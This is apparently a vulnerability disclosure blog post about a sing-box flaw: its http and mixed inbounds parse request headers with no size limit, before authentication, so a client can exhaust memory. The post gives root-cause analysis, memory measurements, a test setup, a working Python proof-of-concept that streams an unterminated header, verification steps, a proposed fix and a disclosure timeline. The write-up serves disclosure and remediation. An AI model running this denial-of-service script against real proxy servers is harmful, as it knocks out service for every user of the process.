---
date: 2026-12-08
category:
  - Security Research
tag:
  - 漏洞分析
  - sing-box
---

# sing-box: unbounded request headers eat the whole process

My agent-based audit framework flagged the `//go:linkname` import and the bare `bufio.Reader` in sing-box's `http` and `mixed` inbounds. Those inbounds call `net/http.readRequest` through `//go:linkname` instead of going through `http.Server`. The header limit lives in the server, so it never applies here, and the inbound does not add one of its own. A client that sends a valid request line and then never terminates a header line keeps the parser growing buffers until the process dies.

I tested this on v1.14.4 (commit c005f35). The advisory lists `<= 1.14.4` as affected.

## Root cause

`source/protocol/http/inbound.go`:

```go
http.HandleConnectionEx(ctx, conn, std_bufio.NewReader(conn), h.authenticator, ...)
```

`source/protocol/mixed/inbound.go` does the same with `reader := std_bufio.NewReader(conn)`.

The dependency `github.com/sagernet/sing` pulls in the stdlib parser directly:

```go
//go:linkname ReadRequest net/http.readRequest
```

`MaxHeaderBytes`, `io.LimitedReader` and `ErrHeaderTooLong` are all implemented in `http.Server.conn.readHeader`, which this path never touches. Underneath, `net/textproto` grows a single line by doubling, and `readMIMEHeader` keeps every line in the header map. Live heap ends up 2 to 4 times the bytes the attacker sends.

There is a second problem. `sing/protocol/http/handshake.go` calls `ReadRequest(reader)` at line 33 and only checks `Proxy-Authorization` at line 37. The allocation happens before authentication, so an inbound with `users` configured is just as reachable.

## What it does to the process

sing-box is one process. Killing it takes down every inbound (SOCKS, shadowsocks, VMess, Clash API) at once.

Numbers from the test box:

- 128 MiB cgroup, one connection: SIGKILL after 48 to 64 MiB of header bytes
- 128 MiB of header bytes: RSS went from about 15 MiB to about 534 MiB
- four connections at 64 MiB each: about 865 MiB in 4.3 seconds

## Setup

```json
{
  "log": { "level": "info" },
  "inbounds": [
    {
      "type": "mixed",
      "listen": "127.0.0.1",
      "listen_port": 2080
    }
  ],
  "outbounds": [{ "type": "direct" }]
}
```

I ran it with a 128 MiB limit so the kill shows up quickly:

```bash
systemd-run --user --unit=sing-box-oom \
  -p MemoryMax=128M -p MemorySwapMax=0 \
  ./sing-box run -c config.json
```

## PoC

```python
#!/usr/bin/env python3
"""sing-box <= 1.14.4 pre-auth header OOM.

Usage: python3 poc.py <host> <port> [mib]
"""
import socket
import sys
import time


def main() -> None:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2080
    mib = int(sys.argv[3]) if len(sys.argv) > 3 else 64

    s = socket.create_connection((host, port), timeout=10)
    # valid request line, then a header that never ends
    s.sendall(b"GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\nX-Pad: ")

    chunk = b"A" * (1024 * 1024)
    for i in range(mib):
        s.sendall(chunk)
        if i % 8 == 7:
            print(f"[*] sent {(i + 1)} MiB")

    print("[*] header never terminated; holding connection open")
    time.sleep(120)
    s.close()


if __name__ == "__main__":
    main()
```

The important part is not sending the final `\r\n\r\n`. As long as the header line has no terminator, `textproto` keeps extending it.

## Verifying

```bash
# terminal 1
systemd-run --user --unit=sing-box-oom -p MemoryMax=128M ./sing-box run -c config.json

# terminal 2
python3 poc.py 127.0.0.1 2080 64

# terminal 3
systemctl --user status sing-box-oom | grep -E 'Memory|Result'
```

You should see `Result: oom-kill`, or watch RSS jump from 15 MiB to several hundred.

The same script works against an `http` inbound with `users` configured. Header parsing finishes before the authenticator gets a chance to return 407.

## Fix

The clean fix is to cap the header area before parsing. Wrap the accepted connection in `io.LimitReader` or a counting reader with a 64 KiB budget and reply `431 Request Header Fields Too Large` when it is exceeded. That limit should be configurable on `http` and `mixed`, and it has to be enforced before `Proxy-Authorization` is checked. It would also help to stop forwarding oversized header lines upstream through `http.Client`. On the dependency side, `sing/protocol/http.HandleConnectionEx` could take the budget from the caller instead of calling unbounded `net/http.readRequest` on a bare reader.

## Timeline

- 2026-11-25: reported to the maintainers privately
- 2026-12-03: CVE requested from MITRE CNA-LR
- 2026-12-08: publication requested on the CVE List

The CVE number will be added here once it is assigned.

## References

- `source/protocol/http/inbound.go`
- `source/protocol/mixed/inbound.go`
- `sing/protocol/http/link.go`
- `sing/protocol/http/handshake.go`
